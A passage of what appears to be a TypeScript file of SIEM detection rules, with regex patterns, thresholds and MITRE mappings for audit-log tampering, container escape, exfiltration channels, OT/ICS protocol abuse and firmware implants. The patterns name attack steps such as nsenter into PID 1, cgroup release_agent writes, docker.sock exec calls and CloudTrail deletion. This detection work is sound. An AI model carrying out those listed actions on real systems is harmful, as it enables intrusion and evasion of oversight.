      { field: "message", operator: "regex", value: "(?i)(\\b(StopLogging|DeleteTrail|PutEventSelectors|DeleteLog(Group|Stream)|DeleteFlowLogs|(Stop|Delete)ConfigurationRecorder|DeleteDeliveryChannel)\\b|UpdateTrail[^\\n]{0,200}IsLogging[^\\n]{0,20}false|Microsoft\\.Insights/diagnosticSettings/delete|logging\\.(sinks|buckets)\\.(delete|update)|Audit(Disabled|BypassEnabled)[^\\n]{0,12}true|(cloud\\s?trail|audit[\\s_-]?log\\w{0,4}|diagnostic[\\s_-]?setting\\w{0,2}|log[\\s_-]?sink)[\\s_-]{0,4}(\\w{1,6}\\s){0,3}(disabl|delet|stopp|turned[\\s_-]?off))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Defense Evasion",
    alertTitle: "Cloud Audit Logging Disabled or Deleted",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1562.008"],
  },

  // ── Network Protocol Abuse ────────────────────────────────────────────────────
  {
    name: "GRE Tunnel Covert Channel",
    description: "Detects use of GRE tunneling for data exfiltration or establishing covert communication channels.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(GRE.*tunnel.*unauthori[sz]ed|GRE.*encapsulation.*anomaly|protocol.*47.*unexpected.*traffic|GRE.*covert.*channel|generic.*routing.*encapsulation.*suspicious|GRE.*egress.*unusual.*volume)" },
    ],
    ruleLogic: { threshold: 5 },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "Exfiltration",
    alertTitle: "GRE Tunnel Covert Channel Detected",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1048"],
  },
  {
    name: "VXLAN Encapsulation Abuse for Lateral Movement",
    description: "Detects abuse of VXLAN encapsulation to bypass network segmentation controls.",
    ruleType: "pattern_match",
    conditions: [
      // Every branch of this rule needed the log to state a CONCLUSION —
      // `.*unauthorized`, `.*anomaly`, `.*detect`, `.*exploit`. No device on
      // this protocol describes its own traffic that way, so the rule could
      // not fire on a real estate however the attack went. The reachability
      // audit passed it because a record built from the rule's own conditions
      // contains the verdict word — that is the gap a per-BRANCH sweep closes
      // and a whole-rule one does not.
      //
      // The verdict branches STAY: a product that genuinely does say this is
      // real evidence. What is added is what the protocol actually puts on the
      // wire, so the rule no longer depends on somebody else's conclusion.
      { field: "message", operator: "regex", value: "(?i)(vxlan[^\\n]{0,30}(abuse|unauthori[sz]|unexpected|inject|spoof|hop)|\\b4789\\b[^\\n]{0,40}(vxlan|encap|tunnel)|VNI[\\s\"':=]{0,3}\\d{1,8}[^\\n]{0,30}(mismatch|unexpected|unknown|not[\\s_-]?configured)|(overlay|tunnel)[^\\n]{0,20}(hop|pivot)[^\\n]{0,20}(segment|vlan|vni))" },
    ],
    ruleLogic: { threshold: 3 },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "Lateral Movement",
    alertTitle: "VXLAN Network Segmentation Bypass",
    mitreTactics: ["TA0008"],
    mitreTechniqueIds: ["T1599"],
  },
  {
    name: "MPLS Label Spoofing Attack",
    description: "Detects MPLS label manipulation attacks that could enable traffic hijacking or network segmentation bypass.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(MPLS.*label.*spoof|MPLS.*label.*manipulation.*attack|multiprotocol.*label.*switch.*anomaly|MPLS.*traffic.*injection|LDP.*session.*hijack|MPLS.*VPN.*route.*leak)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Network Attack",
    alertTitle: "MPLS Label Spoofing Attack Detected",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1599"],
  },

  // ── Behavioral Analytics / UEBA Advanced ─────────────────────────────────────
  {
    name: "User Behavior Velocity Anomaly",
    description: "Detects users accessing resources at an impossibly fast rate across geographically distributed locations.",
    ruleType: "threshold",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(login.*from.*different.*country|geographic.*velocity.*anomaly|impossible.*travel.*speed|user.*auth.*multi.*location|login.*geo.*distance.*anomaly)" },
    ],
    ruleLogic: { threshold: 2, groupBy: "user", timeWindow: 60 },
    timeWindowMinutes: 60,
    outputSeverity: "high",
    outputCategory: "Anomalous Activity",
    alertTitle: "Impossible Travel / Geographic Velocity Anomaly",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1078"],
  },
  {
    name: "Abnormal Data Access Volume by User",
    description: "Detects when a user accesses significantly more data than their historical baseline, indicating possible insider threat or account compromise.",
    ruleType: "threshold",
    conditions: [
      // THE THRESHOLD IS THE DETECTOR, AND THE PATTERN WAS ASKING FOR ITS ANSWER.
      // This is a threshold rule: 100 events per user in the window. Every branch of
      // the old pattern then required the LOG to say the volume was already a spike,
      // an anomaly, excessive or above baseline — and a product that can say that has
      // done the counting itself, which is precisely when the threshold is not needed.
      // So the rule could only fire on records that made it redundant, and on the
      // ordinary ones it is built for it fired on nothing. Measured: an auditd PATH
      // record for a file read off a share — `type=PATH name="/srv/share/customers/
      // row_0441.pdf" nametype=NORMAL uid=1001 comm="smbd"` — reached NOTHING.
      //
      // The pattern now matches one file being read, which is what the counter needs
      // a hundred of. Grouping is by `user`, so a hundred files opened by one person
      // inside the window is the finding — the shape of a mass copy off a file share,
      // which is how a departing employee and a ransomware crew both start.
      //
      // AND THE AUDITD BRANCH NOW HAS TO NAME DATA. It read `type=PATH … name=` — ANY
      // auditd PATH record with a filename — and a PATH record is written for every
      // watched operation, not just a read: creates, renames, chmods, config management
      // walking /etc. The threshold bench caught it on a decoy written for an unrelated
      // rule: Ansible deploying an SSH key under `auid=0` counted toward this rule, and
      // because the grouping key is the user, every root-run auditd record on the box
      // falls into ONE bucket — a hundred of anything root does in an hour raised a HIGH
      // "Abnormal Data Access Volume Detected". On a server with a watch on /etc or
      // /home that is a continuous alert.
      //
      // The branch now requires the named file to look like DATA (an office, archive,
      // image, mail-store, database or text extension), which is what "data access
      // volume" means and what the share record this rule was rewritten for carries:
      // `/srv/share/customers/row_0441.pdf`. `authorized_keys`, a `.service` unit and a
      // cron file are not data being read, and they no longer count.
      { field: "message", operator: "regex", value: "(?i)((?:type=PATH|type=OPEN)[^\\n]{0,120}name=\"?[^\"\\n]{0,90}\\.(?:pdf|docx?|xlsx?|pptx?|csv|tsv|zip|rar|7z|gz|jpe?g|png|txt|rtf|pst|msg|eml|sql|dmp|bak|mdb)\\b|\\bsmbd?\\b[^\\n]{0,60}(?:open|read|get)|(?:file|object|blob|document)[\\s_-]?(?:read|open|download|access|get)\\b|\\bGetObject\\b|\\bFileAccessed\\b|\\bFileDownloaded\\b|EventID[\"'=:\\s]{1,4}462[34]\\b|\\baccessmask\\b)" },
      // The records that are not a person reading a file: a backup or an indexer
      // walking the share, and a WRITE rather than a read. Both would otherwise bury
      // the finding, because a backup reads every file there is.
      { field: "message", operator: "not_regex", value: "(?i)(\\b(?:backup|veeam|bacula|restic|borg|rsync|robocopy|tar|indexer|antivirus|defender|clamd|crowdstrike)\\b|\\bsvc_backup\\b|comm=\"(?:rsync|tar|gzip|clamd|freshclam)\"|accessmask[\"'=:\\s]{1,4}0x2\\b|\\bWRITE_DATA\\b)" },
    ],
    ruleLogic: { threshold: 100, groupBy: "user" },
    timeWindowMinutes: 60,
    outputSeverity: "high",
    outputCategory: "Insider Threat",
    alertTitle: "Abnormal Data Access Volume Detected",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1213"],
  },
  // WITHDRAWN: "After-Hours Administrative Activity" — the pack13 twin of this
  // rule is withdrawn in the same commit, with the reasoning recorded there:
  // business hours are a property of the tenant, not of the record, and the one
  // rule that says so honestly ships disabled waiting for a reader.
  {
    name: "Stale Account Sudden Activity",
    description: "Detects accounts that have been dormant for 90+ days suddenly becoming active, indicating potential account takeover.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(dormant.*account.*activity|stale.*account.*login|inactive.*account.*active|account.*last.*login.*90.*days|account.*dormant.*reauthenticate|long.*inactive.*account.*login|account.*unused.*90.*days.*access)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Anomalous Activity",
    alertTitle: "Dormant Account Suddenly Active",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1078"],
  },
  {
    name: "User Accessing Unusual Systems",
    description: "Detects users accessing systems they have never accessed before or that are outside their peer group's normal access pattern.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(user.*first.*time.*access.*system|peer.*group.*outlier.*access|access.*unusual.*resource.*user|user.*never.*accessed.*this.*host|first.*auth.*to.*system.*anomaly|access.*outside.*peer.*baseline)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 10,
    outputSeverity: "medium",
    outputCategory: "Anomalous Activity",
    alertTitle: "User Accessing Unusual/New System",
    mitreTactics: ["TA0008"],
    mitreTechniqueIds: ["T1078"],
  },

  // ── MITRE T1499 Endpoint Denial of Service Sub-Techniques ────────────────────
  {
    name: "OS Exhaustion via Kernel Flooding",
    description: "Detects attempts to exhaust OS kernel resources through excessive system calls or memory pressure.",
    ruleType: "threshold",
    conditions: [
      // Every branch here was an analyst's summary ("fork bomb detected"). The
      // machine says it first and says it precisely: nginx runs out of worker
      // connections, Apache reaches MaxRequestWorkers, the shell cannot fork,
      // conntrack fills. Those fixed strings are the detection.
      { field: "message", operator: "regex", value: "(?i)(worker_connections are not enough|Too many open files|accept4?\\(\\) failed \\(24|\\bEMFILE\\b|server reached Max(RequestWorkers|Clients)|MaxRequestWorkers[^\\n]{0,40}reached|cannot fork|fork: Resource temporarily unavailable|nf_conntrack: table full|TCP: out of memory|too many processes|pthread_create failed)" },
    ],
    ruleLogic: { threshold: 3 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Impact",
    alertTitle: "OS Kernel Resource Exhaustion Attack",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1499.001"],
  },
  {
    // The three rules carrying T1195.002 all wait for someone to say "supply
    // chain compromise". The package manager says the useful thing first, and
    // says it in a fixed string: apt reports the signature it could not verify,
    // npm reports EINTEGRITY, Windows reports an Authenticode failure. A package
    // that installs despite a failed signature check is the moment to look, and
    // it is the moment no rule was watching.
    name: "Package Signature or Integrity Verification Failed",
    description: "Detects a software package installing despite a failed signature, checksum or publisher-certificate check — apt/GPG NO_PUBKEY, npm EINTEGRITY, or an Authenticode failure.",
    ruleType: "pattern_match",
    conditions: [
      // `signature verification failed` IS NOT A PACKAGE EVENT ON ITS OWN. That
      // phrase was the rule's first branch, unqualified, at HIGH severity — and
      // it is the sentence emitted by every subsystem that checks a signature.
      // A DKIM failure raised this rule, which was found while watching a
      // different gate's output: forwarded mail breaks DKIM constantly, so this
      // fired on ordinary mail flow, and TLS peer certificates, SAML assertions
      // and JWTs all read the same way.
      //
      // The phrase now needs a package manager, package, installer or repository
      // beside it — in either direction, because apt writes the tool first and a
      // mirror error writes the noun after. Every specific branch is untouched:
      // apt's own wording, NO_PUBKEY, dnf's `GPG check FAILED`, npm's
      // EINTEGRITY, Authenticode and publisher-certificate changes never needed
      // qualifying, because none of them is ambiguous about what it is checking.
      { field: "message", operator: "regex", value: "(?i)((apt|dpkg|\\brpm\\b|yum|dnf|npm|package|installer|repositor)[^\\n]{0,50}signature\\s+verification\\s+fail|signature\\s+verification\\s+fail[^\\n]{0,50}(package|repositor)|following signatures couldn'?t be verified|NO_PUBKEY|GPG (error[^\\n]{0,60}(\\binvalid|\\bexpired)|check FAILED)|integrity check(sum)? fail|\\bEINTEGRITY|package[^\\n]{0,40}(\\bhash|\\bchecksum|\\bdigest)[^\\n]{0,20}mismatch|publisher\\s+certificate\\s+(\\bchanged|\\bmismatch|\\buntrusted)|Authenticode[^\\n]{0,30}(\\bfail|\\binvalid|\\buntrusted))" },
    ],
    ruleLogic: { threshold: 1, groupBy: "hostname" },
    timeWindowMinutes: 15,
    outputSeverity: "high",
    outputCategory: "Initial Access",
    alertTitle: "Package Signature Verification Failed",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1195.002"],
  },

  // ── MITRE T1496 Resource Hijacking Sub-Techniques ────────────────────────────
  {
    name: "Container Escape for Host Resource Hijacking",
    description: "Detects container escapes followed by access to host GPU/CPU resources for unauthorized computation.",
    ruleType: "sequence",
    conditions: [
      // Rewritten on real evidence. "docker.*escape.*host.*mining" is a story, not a
      // log line. The escapes leave concrete traces: nsenter entering PID 1's
      // namespaces, a read through /proc/1/root, the cgroup release_agent and
      // core_pattern writes, and a container asking for the host's PID or network
      // namespace while privileged.
      { field: "message", operator: "regex", value: "(?i)(\\bnsenter\\b[^\\n]{0,80}(--target[\\s=]?1\\b|-t\\s{0,2}1\\b)|\\/proc\\/1\\/(root|ns\\/(mnt|pid|net|ipc))|release_agent[^\\n]{0,70}(write|echo|notify_on_release)|\\bcore_pattern\\b[^\\n]{0,40}(\\||echo|tee)|docker\\.sock[^\\n]{0,70}(containers\\/create|\\/exec|curl|POST)|privileged[\\s:=\\\"]{1,4}true[^\\n]{0,90}(hostPID|hostNetwork|hostIPC)[\\s:=\\\"]{1,4}true|unshare[^\\n]{0,40}chroot)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 10,
    outputSeverity: "critical",
    outputCategory: "Impact",
    alertTitle: "Container Escape for Host Resource Hijacking",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1496"],
  },

  // ── MITRE T1567 Exfiltration Over Web Services Sub-Techniques ────────────────
  {
    name: "Data Exfiltration via Pastebin/Code Sharing Sites",
    description: "Detects data exfiltration through Pastebin, GitHub Gists, or similar code sharing services.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(pastebin.*upload.*data|paste.*site.*large.*post|ghostbin.*upload|hastebin.*post.*sensitive|privatebin.*upload.*anomaly|exfil.*via.*pastebin|rentry.co.*upload)" },
    ],
    ruleLogic: { threshold: 3 },
    timeWindowMinutes: 15,
    outputSeverity: "high",
    outputCategory: "Exfiltration",
    alertTitle: "Data Exfiltration via Code Sharing Site",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1567"],
  },
  {
    name: "Exfiltration via Encrypted Messaging Apps",
    description: "Detects data sent through encrypted messaging applications (Signal, Telegram, WhatsApp) from corporate endpoints.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(telegram.*upload.*corporate|signal.*desktop.*file.*upload|whatsapp.*web.*file.*transfer.*corporate|encrypted.*messaging.*data.*exfil|corporate.*data.*telegram.*bot|telegram.*API.*large.*send)" },
    ],
    ruleLogic: { threshold: 5 },
    timeWindowMinutes: 15,
    outputSeverity: "high",
    outputCategory: "Exfiltration",
    alertTitle: "Corporate Data Exfiltration via Encrypted Messaging",
    mitreTactics: ["TA0010"],
    mitreTechniqueIds: ["T1567"],
  },

  // ── MITRE T1205 Traffic Signaling Variants ───────────────────────────────────
  {
    name: "Traffic Signaling via Wake-on-LAN Packets",
    description: "Detects abuse of Wake-on-LAN magic packets as a covert signaling channel to trigger malware execution.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(WoL.*magic.*packet.*suspicious|wake-on-LAN.*anomalous.*source|WoL.*unexpected.*host|magic.*packet.*covert.*signal|udp.*9.*broadcast.*WoL.*anomaly|wake.*on.*LAN.*unexpected)" },
    ],
    ruleLogic: { threshold: 3 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Command and Control",
    alertTitle: "Wake-on-LAN Covert Signaling Detected",
    mitreTactics: ["TA0011"],
    mitreTechniqueIds: ["T1205"],
  },

  // ── Advanced Threat Actor TTPs ────────────────────────────────────────────────
  {
    name: "APT29 Cozy Bear TTP - WellMess Malware",
    description: "Detects indicators associated with APT29 (Cozy Bear) WellMess/WellMail malware used against COVID-19 research.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(wellmess.*malware|wellmail.*C2|APT29.*wellmess|cozy.*bear.*malware.*detect|SVR.*wellmess|YTTRIUM.*malware|well.*mess.*golang.*C2|\\bwellmess|\\bwellmail)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "APT",
    alertTitle: "APT29 WellMess Malware Activity",
    mitreTactics: ["TA0011"],
    mitreTechniqueIds: ["T1071.001"],
  },
  {
    name: "TA453 Charming Kitten Spearphishing",
    description: "Detects TA453 (Charming Kitten/APT35) spearphishing campaigns targeting journalists, researchers, and government officials.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(charming.*kitten.*phish|APT35.*spearphish|TA453.*campaign|phosphorus.*APT.*phish|charming.*kitten.*credential.*harvest|COBALT.*ILLUSION.*phish|APT35.*journalist.*target)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "APT",
    alertTitle: "TA453 Charming Kitten Spearphishing Detected",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1566.002"],
  },

  // ── Threat Hunting Rules ──────────────────────────────────────────────────────
  {
    name: "Registry Key Hiding via Null Byte",
    description: "Detects malware hiding registry keys using null bytes or other tricks to evade registry security tools.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(registry.*null.*byte.*hide|registry.*key.*hidden.*null|HKLM.*null.*char.*evade|registry.*cloak.*null.*byte|registry.*stealth.*null|hidden.*registry.*entry.*null)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Registry Key Hiding via Null Byte Detected",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1112"],
  },
  {
    name: "NTFS Alternate Data Stream Abuse",
    description: "Detects use of NTFS Alternate Data Streams (ADS) to hide malicious code or data within legitimate files.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(NTFS.*alternate.*data.*stream.*exec|ADS.*hidden.*execute|type.*file.*>.*file:stream|wscript.*file:stream|notepad.*ads.*stream|hidden.*stream.*NTFS.*exec|cmd=[^\\n>]{0,300}>\\s?[^\\n>]{1,200}\\.[a-z0-9]{1,5}:[a-z_$][\\w.$-]{0,60})" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "NTFS Alternate Data Stream Abuse Detected",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1564.004"],
  },

  // ── Identity and Access Governance ───────────────────────────────────────────
  {
    name: "Orphaned Account High-Privilege Access",
    description: "Detects access by orphaned or unmanaged accounts with high-privilege permissions that should have been deprovisioned.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence, as two conditions. An orphaned account is one whose
      // owner has gone -- the identity system knows that and says so -- and the
      // finding is that it is STILL BEING USED, and used for something privileged.
      // Neither half alone is a finding: dormant accounts exist in every directory,
      // and privileged access is what admins do.
      { field: "message", operator: "regex", value: "(?i)(orphan\\w{0,3}[^\\n]{0,40}account|no[\\s_-]?(owner|manager)[^\\n]{0,30}(account|identity)|account[^\\n]{0,30}(owner|manager)[^\\n]{0,20}(left|terminated|departed|null|unknown)|unowned[\\s_-]?(account|identity)|dormant[^\\n]{0,30}account)" },
      { field: "message", operator: "regex", value: "(?i)(\\badmin|privileg|domain[\\s_-]?admin|\\broot\\b|elevated|\\bsudo\\b|global[\\s_-]?administrator|owner[\\s_-]?role)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Unauthorized Access",
    alertTitle: "Orphaned Account with High Privileges Active",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1078"],
  },
  {
    name: "Role Mining Anomaly - Excessive Permission Accumulation",
    description: "Detects users or service accounts accumulating excessive permissions over time through role creep.",
    ruleType: "threshold",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(role.*permission.*accumulate|excessive.*role.*assignment|permission.*creep.*detect|user.*roles.*exceed.*baseline|access.*right.*accumulate.*anomaly|role.*creep.*user)" },
    ],
    ruleLogic: { threshold: 5, groupBy: "user" },
    timeWindowMinutes: 1440,
    outputSeverity: "medium",
    outputCategory: "Privilege Escalation",
    alertTitle: "Excessive Permission Accumulation (Role Creep)",
    mitreTactics: ["TA0004"],
    mitreTechniqueIds: ["T1078"],
  },

  // ── OT/ICS Protocol Deep Coverage ────────────────────────────────────────────
  {
    name: "EtherNet/IP Unauthorized Tag Write",
    description: "Detects unauthorized write operations to EtherNet/IP tags, which could manipulate industrial process parameters.",
    ruleType: "pattern_match",
    conditions: [
      // Every branch of this rule needed the log to state a CONCLUSION —
      // `.*unauthorized`, `.*anomaly`, `.*detect`, `.*exploit`. No device on
      // this protocol describes its own traffic that way, so the rule could
      // not fire on a real estate however the attack went. The reachability
      // audit passed it because a record built from the rule's own conditions
      // contains the verdict word — that is the gap a per-BRANCH sweep closes
      // and a whole-rule one does not.
      //
      // The verdict branches STAY: a product that genuinely does say this is
      // real evidence. What is added is what the protocol actually puts on the
      // wire, so the rule no longer depends on somebody else's conclusion.
      { field: "message", operator: "regex", value: "(?i)(ethernet[\\s/_-]?ip[^\\n]{0,30}(unauthori[sz]|tag[\\s_-]?write|service[\\s\"':=]{0,3}(0x)?(4d|53|10)\\b)|\\bCIP\\b[^\\n]{0,30}(write[\\s_-]?tag|Set_Attribute_Single|service[\\s\"':=]{0,3}0x(4d|53))|\\b44818\\b[^\\n]{0,40}(write|forward_open)|(Allen[\\s_-]?Bradley|Rockwell|Logix)[^\\n]{0,30}(tag[\\s_-]?write|unauthori[sz]|program[\\s_-]?mode))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "ICS/OT",
    alertTitle: "EtherNet/IP Unauthorized Tag Write",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565.002"],
  },
  {
    name: "PROFINET IO Manipulation Attack",
    description: "Detects unauthorized manipulation of PROFINET IO communications used in Siemens and other industrial systems.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. PROFINET's discovery protocol, DCP, can rename a
      // device or change its address with an unauthenticated broadcast -- which is how
      // an attacker knocks a field device off the bus. An AR abort is the same outcome
      // by another route: the controller loses its connection and the process stops.
      //
      // The first branch carries NO verdict word, deliberately. Every other branch
      // here waits for an ICS monitor to reach a conclusion, which makes the rule a
      // relay of someone else's alert -- the dead-branch audit failed it outright for
      // having no branch of its own. A DCP Set and an AR abort are protocol events,
      // facts the capture contains whether or not anyone has judged them.
      { field: "message", operator: "regex", value: "(?i)(profinet[^\\n]{0,40}(\\bDCP\\b[^\\n]{0,24}(set|flash)|AR[\\s_-]?abort)|profinet[^\\n]{0,60}(IO[\\s_-]?data[^\\n]{0,30}(manipulat|inject|spoof)|alarm[^\\n]{0,20}flood)|\\bDCP\\b[^\\n]{0,30}(set|identify)[^\\n]{0,50}(unauthori[sz]ed|unexpected|rogue)|(PN-?IO|PROFINET)[^\\n]{0,50}(device[\\s_-]?name|station)[^\\n]{0,40}(chang|overwrit)[^\\n]{0,40}(unauthori[sz]ed|unexpected))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "ICS/OT",
    alertTitle: "PROFINET IO Manipulation Detected",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565.002"],
  },
  {
    name: "BACnet Building Automation Unauthorized Command",
    description: "Detects unauthorized BACnet commands that could manipulate building automation systems including HVAC and access control.",
    ruleType: "pattern_match",
    conditions: [
      // Every branch of this rule needed the log to state a CONCLUSION —
      // `.*unauthorized`, `.*anomaly`, `.*detect`, `.*exploit`. No device on
      // this protocol describes its own traffic that way, so the rule could
      // not fire on a real estate however the attack went. The reachability
      // audit passed it because a record built from the rule's own conditions
      // contains the verdict word — that is the gap a per-BRANCH sweep closes
      // and a whole-rule one does not.
      //
      // The verdict branches STAY: a product that genuinely does say this is
      // real evidence. What is added is what the protocol actually puts on the
      // wire, so the rule no longer depends on somebody else's conclusion.
      { field: "message", operator: "regex", value: "(?i)(bacnet[^\\n]{0,30}(unauthori[sz]|unexpected|WriteProperty|ReinitializeDevice|DeviceCommunicationControl|service[\\s\"':=]{0,3}(12|17|20)\\b)|\\b47808\\b[^\\n]{0,40}(write|reinit|command)|(WriteProperty|ReinitializeDevice|DeviceCommunicationControl)[^\\n]{0,40}(object|device|instance)|BBMD[^\\n]{0,20}(foreign[\\s_-]?device|registration))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "ICS/OT",
    alertTitle: "BACnet Building Automation Unauthorized Command",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565"],
  },
  {
    name: "IEC 61850 Substation Automation Attack",
    description: "Detects attacks against IEC 61850 GOOSE and SV protocol communications used in electrical substation automation.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. GOOSE messages carry a state number that only ever
      // increases; a REGRESSION means somebody replayed or forged one, and that is
      // the canonical substation attack -- it is how a breaker is tripped by a
      // packet. Substation IDS products report stNum by name, which is why this can
      // be matched at all.
      { field: "message", operator: "regex", value: "(?i)(\\bGOOSE\\b[^\\n]{0,60}(stNum|sqNum)[^\\n]{0,50}(regress|decreas|replay|spoof|mismatch|unexpected)|\\bGOOSE\\b[^\\n]{0,40}(inject|spoof|forged|flood)|(\\bMMS\\b|IEC[\\s_-]?61850)[^\\n]{0,60}(SelectWithValue|Operate|setVal|ctlVal)[^\\n]{0,50}(unauthori[sz]ed|unexpected|denied)|sampled[\\s_-]?value[^\\n]{0,40}(inject|spoof|forged)|\\bXCBR\\b[^\\n]{0,40}(oper|ctlVal))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "ICS/OT",
    alertTitle: "IEC 61850 Substation Automation Attack",
    mitreTactics: ["TA0040"],
    mitreTechniqueIds: ["T1565.002"],
  },

  // ── Firmware & Hardware Attacks ───────────────────────────────────────────────
  {
    name: "UEFI/BIOS Firmware Modification Detected",
    description: "Detects attempts to modify UEFI/BIOS firmware, which can establish persistent implants that survive OS reinstallation.",
    ruleType: "pattern_match",
    conditions: [
      // Survivor of 4 rules that all fired on each other's constructed
      // records. A library-wide multiplicity sweep found them: the alert bench
      // only measures rules a SCENARIO reaches, and none of these had one, so
      // the duplication cost nothing until the signal arrived. The naive union
      // of their patterns overflowed the 500-char shape ceiling -- because
      // near-duplicates repeat each other -- so this is written out by hand,
      // and the shared evidence collapsing makes it shorter AND better than any
      // single member was.
      { field: "message", operator: "regex", value: "(?i)(\\bLoJax\\b|\\bMosaicRegressor\\b|\\bMoonBounce\\b|\\bCosmicStrand\\b|\\bBlackLotus\\b|\\bESPecter\\b|\\bTrickBoot\\b|(UEFI|BIOS|SPI\\s?flash|firmware)[^\\n]{0,40}(implant|bootkit|rootkit|infect|unsigned\\s?(write|update)|unauthori[sz]ed\\s?(write|flash|update))|(flashrom|chipsec|afuwin|fpt(w)?64)[^\\n]{0,40}(-w|write|program)|(SecureBoot|Secure Boot)[^\\n]{0,20}(disabl|off|bypass)|BootOrder[^\\n]{0,30}(modif|overwrit)|\\bbootmgfw\\.efi\\b[^\\n]{0,30}(replac|overwrit|modif))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Persistence",
    alertTitle: "UEFI/BIOS Firmware Modification Attempt",
    mitreTactics: ["TA0003"],
    mitreTechniqueIds: ["T1542.001"],
  },
  {
    name: "Thunderbolt/DMA Attack Detected",
    description: "Detects Thunderbolt DMA attacks (Thunderspy) that bypass OS authentication via direct memory access.",
    ruleType: "pattern_match",
    conditions: [
      // Every branch needed the word "attack". The observables are the tool name,
      // DMA protection being off, IOMMU disabled, and a PCIe device appearing at
      // the lock screen. An ordinary Thunderbolt dock stays quiet.
      { field: "message", operator: "regex", value: "(?i)(\\bthunderspy|(thunderbolt|\\bpcie|\\bfirewire)[^\\n]{0,40}(\\bdma|direct[\\s_-]?memory)|(\\bdma|direct[\\s_-]?memory[\\s_-]?access)[^\\n]{0,40}(thunderbolt|\\bpcie|\\bfirewire)|(\\bIOMMU|VT-d|DMA[\\s_-]?remapping)[^\\n]{0,30}(\\bdisabl|\\boff|\\bbypass)|kernel[\\s_-]?DMA[\\s_-]?protection[^\\n]{0,20}(\\boff|\\bdisabl)|(\\bpciehp|thunderbolt)[^\\n]{0,60}(unauthori[sz]ed|not[\\s_-]?approved|\\bdenied)|new[\\s_-]?(pci|thunderbolt)[\\s_-]?device[^\\n]{0,40}(\\bboot|\\blocked|\\bscreen))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Initial Access",
    alertTitle: "Thunderbolt/DMA Physical Attack Detected",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1200"],
  },

  // ── CI/CD Pipeline & DevOps Security ─────────────────────────────────────────
  {
    name: "Malicious NPM/PyPI Package Published",
    description: "Detects indicators of malicious package publishing to NPM or PyPI registries for supply chain attacks.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. A registry does not label its own packages
      // malicious. What a CI log shows is the install hook doing something an install
      // hook has no business doing -- a postinstall or setup.py that reaches the
